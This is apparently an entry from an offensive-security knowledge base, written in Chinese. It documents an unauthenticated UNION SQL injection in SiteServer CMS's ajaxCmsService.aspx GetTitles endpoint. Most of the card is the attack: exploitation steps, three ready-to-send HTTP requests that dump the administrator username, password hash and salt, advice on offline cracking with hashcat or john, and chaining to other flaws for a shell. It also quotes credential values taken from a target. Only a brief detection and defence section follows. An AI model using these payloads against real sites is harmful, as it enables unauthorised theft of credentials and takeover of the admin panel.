---
id: web-generic-sqli-siteserver-ajaxcmsservice-gettitles-union-admin
title: SiteServer ajaxCmsService GetTitles 的 title 参数 UNION 注入：拖 bairong_Administrator 的账号/口令/盐
type: scenario
domain: web
path: web/generic/sqli
technique: siteserver-ajaxcms-gettitles-union-sqli
tags:
- sqli
- siteserver
- dotnet
- mssql
- union
- admin-credential
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V903
  verified_at: '2026-11-17T12:37:20+08:00'
  notes: 已对照原文+图10/11核对：GetTitles 的 title=a',0) > 0 union select TOP 2 Username/TOP 1 Password/TOP 2 PasswordSalt from bairong_Administrator-- 三条 URL 及回显 Admin/leonsec/D79FHgmyyy5RH7WnljqNBQ== 与原文逐字一致，HackBar 截图佐证。核对时修正一处：原文未说明哈希算法，删去『原文为带盐的 SHA1 类』，改为按 SiteServer PasswordFormat/哈希算法离线破解（原文未破解）。dedup 近邻 mssql-bitnot/siteserver-cve-2021-42655 为不同端点/不同注入手法，非同链。affected_versions 原文未标，不设。PoC 未复跑。
url: /docs/web/generic/sqli/web-generic-sqli-siteserver-ajaxcmsservice-gettitles-union-admin/
draft: false
kb_aliases:
- SiteServer SQL 注入
- ajaxCmsService.aspx GetTitles
- bairong_Administrator 注入
- SiteServer 管理员表拖库
- title 参数注入
---

## 一句话结论

SiteServer 的 `/SiteServer/Ajax/ajaxCmsService.aspx?type=GetTitles` 接口把 `title` 参数拼进 SQL 查询，构造 `a',0) > 0 union select TOP 2 Username from bairong_Administrator--` 之类的 UNION 注入即可把管理员表的 Username、Password、PasswordSalt 依次回显到标题列表里，实现未授权拖管理员凭据（带盐哈希）。

## 原理

- 接口按 `type=GetTitles&publishmentSystemId=1&nodeId=1&title=<用户输入>` 查询内容标题；`title` 直接进入 SQL 字符串拼接，未参数化。
- 传入 `a',0) > 0 union select TOP 2 Username from bairong_Administrator--` 时，原查询条件被闭合，UNION 的第二个 SELECT 从 `bairong_Administrator` 取 `Username`，接口把查询结果作为标题列表返回，页面/JSON 中即出现管理员用户名（如 `Admin`）。
- 把 SELECT 列换成 `TOP 1 Password`、`TOP 2 PasswordSalt` 可依次取出管理员口令哈希与盐（原文得到 `leonsec` 与 `D79FHgmyyy5RH7WnljqNBQ==` 形式的盐）。
- 这是 MSSQL 语法（`TOP n`、`--` 注释）；`bairong_Administrator` 是 SiteServer 默认管理员表。
- 为什么有效：接口无鉴权且对 JSON/AJAX 参数不做类型校验，标题列表直接把查询结果回显，构成经典 UNION 注入。

## 触发条件

- 目标为 SiteServer CMS 且 `SiteServer/Ajax/ajaxCmsService.aspx` 可访问。
- 后端为 SQL Server（原文使用 TOP 语法），`bairong_Administrator` 表存在。
- `title` 参数未参数化/未过滤，查询结果能回显到响应。
- 管理员口令为加盐哈希，需进一步离线破解（原文未破解）。

## 利用步骤

1. 访问 `ajaxCmsService.aspx?type=GetTitles&publishmentSystemId=1&nodeId=1&title=a',0) > 0 union select TOP 2 Username from bairong_Administrator--`，读取响应中的管理员用户名。
2. 将 SELECT 改为 `TOP 1 Password from bairong_Administrator`，取出管理员口令哈希。
3. 将 SELECT 改为 `TOP 2 PasswordSalt from bairong_Administrator`，取出盐。
4. 用 hashcat/john 按 SiteServer 的 PasswordFormat/哈希算法离线破解（原文拿到盐后未破解）；或结合其它漏洞（如远程模板下载）直接 getshell。
5. 用破解出的账号登录 `/siteserver/login.aspx` 进一步操作后台。

## PoC

```http
GET /SiteServer/Ajax/ajaxCmsService.aspx?type=GetTitles&publishmentSystemId=1&nodeId=1&title=a%27,0)%20%3E%200%20union%20select%20TOP%202%20Username%20from%20bairong_Administrator-- HTTP/1.1
Host: target
```

```http
GET /SiteServer/Ajax/ajaxCmsService.aspx?type=GetTitles&publishmentSystemId=1&nodeId=1&title=a%27,0)%20%3E%200%20union%20select%20TOP%201%20Password%20from%20bairong_Administrator-- HTTP/1.1
Host: target
```

```http
GET /SiteServer/Ajax/ajaxCmsService.aspx?type=GetTitles&publishmentSystemId=1&nodeId=1&title=a%27,0)%20%3E%200%20union%20select%20TOP%202%20PasswordSalt%20from%20bairong_Administrator-- HTTP/1.1
Host: target
```

响应中依次出现 `Admin`、`leonsec`、`D79FHgmyyy5RH7WnljqNBQ==` 等值。原文在目标环境验证；PoC 未在本机复跑。

## 变体与关联

- **报错注入/布尔盲注**：若 UNION 列数不匹配或结果不回显，可改用 MSSQL 报错函数（convert/cast）或时间盲注。
- **SiteServer 其它注入**：库内已有 [[web-generic-sqli-siteserver-cve-2021-42655-librarytext-udf]]（libraryText/list 堆叠注入写 UDF），本卡是另一端点/另一版本形态。
- **前置链价值**：拿到管理员账号后可进入后台，再结合 [[web-generic-file-upload-siteserver-template-zip-aspx]] 的模板导入 getshell；但原文的下载接口本身未授权，无需破解。
- 边界：参数化查询、WAF 拦截 union/TOP、非 MSSQL 后端时失效。

## 检测与防御

- 检测：`title` 参数含 `'`、`union`、`TOP`、`--` 等；`ajaxCmsService.aspx` 异常高频请求与超长参数。
- 防御：参数化查询/ORM 重写 `GetTitles`；接口加鉴权与参数白名单；WAF 拦截 SQL 关键字；管理员口令使用强哈希并定期轮换。
